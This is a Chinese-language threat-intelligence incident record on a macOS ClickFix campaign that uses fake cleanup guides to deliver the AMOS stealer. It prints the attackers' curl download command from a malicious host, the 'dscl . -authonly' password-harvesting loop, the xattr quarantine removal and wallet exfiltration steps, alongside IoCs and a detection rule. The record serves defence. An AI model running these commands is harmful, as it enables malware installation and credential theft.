---
title: "[事件] macOS ClickFix 假磁盘清理与系统工具指南终端命令投递AMOS"
category: "ClickFix命令诱导"
hop: "Hop 28B"
active_period: "2025-05 – 2026-05"
region: "全球 macOS 用户（多语种）"
target_os: "macOS"
schema_version: v2.2
status: verified
sources_count: 2
tags:
  - 事件档案
  - ClickFix命令诱导
  - "Hop 28B"
---

# [事件] macOS ClickFix 假磁盘清理与系统工具指南终端命令投递AMOS

> **归属类别**：`[ClickFix命令诱导] ClickFix Inducement` ｜ **活跃周期**：2025-05 – 2026-05 ｜ **主要波及地区**：全球 macOS 用户（多语种） ｜ **目标端侧**：macOS ｜ **关联组织/家族**：AMOS / macOS ClickFix 团伙

## 一、事件核心摘要

微软（2026-05）披露多语言假 macOS 清理/排障博客（托管于 Medium、Craft、Squarespace 等，如 `cleanmymacos.org`）诱导用户复制 Base64 编码的 `curl`/`osascript` 命令粘贴至 Terminal 执行，直接绕过 Finder 的 Gatekeeper 校验，借 `dscl . -authonly` 死循环弹窗套取开机密码并植入 AMOS。

## 二、4 阶段端侧诱骗与交互行为链

- 1. 排障清理指南 SEO 引流：借 Medium/Craft/Squarespace 托管假 macOS 磁盘清理或系统修复教程。
- 2. Terminal 粘贴绕过 Gatekeeper：诱导复制 Base64 命令在 Terminal 执行，跳过 Finder 的签名与公证检查。
- 3. `dscl` 校验死循环套取密码：弹出高仿系统密码框并经 `dscl . -authonly` 校验真伪，提权移除 `xattr` 隔离属性。
- 4. 窃密与替换硬件钱包 App：拉取 `/tmp/update`（AMOS）打包 `/tmp/out.zip` 外传钥匙串与钱包，甚至篡改 Ledger/Trezor 应用。

## 三、关键指标、损失数据与伪装特征（IoCs / Markers）

- 仿冒站：`cleanmymacos.org`、`macclean.craft.me`；命令：`curl -o /tmp/update https://applemacios.com/getrur/update`；持久化：`com.finder.helper.plist`。

## 四、一手权威报告逐字原话

> Unlike application bundles opened through Finder—which might be subjected to Gatekeeper verification checks such as code signing and notarization—scripts downloaded and launched directly through Terminal (for example, by using osascript or shell interpreters) don't undergo the same evaluation.

## 五、端侧安全检测智能体防御锚点（SG / HSDR / page-tagger / 3B Agent）

- HSDR: 拦截 Terminal 粘贴执行后立即调用 `dscl . -authonly` + `sudo -S xattr -c` 移除 `/tmp/` 下载文件隔离属性。

## 六、一手权威信源

- [ClickFix campaign uses fake macOS utilities lures to deliver infostealers - Microsoft (2026-05-06)](https://www.microsoft.com/en-us/security/blog/2026/05/06/clickfix-campaign-uses-fake-macos-utilities-lures-deliver-infostealers/)
- [Think before you Click(Fix): Analyzing the ClickFix social engineering technique - Microsoft](https://www.microsoft.com/en-us/security/blog/2025/08/21/think-before-you-clickfix-analyzing-the-clickfix-social-engineering-technique/)
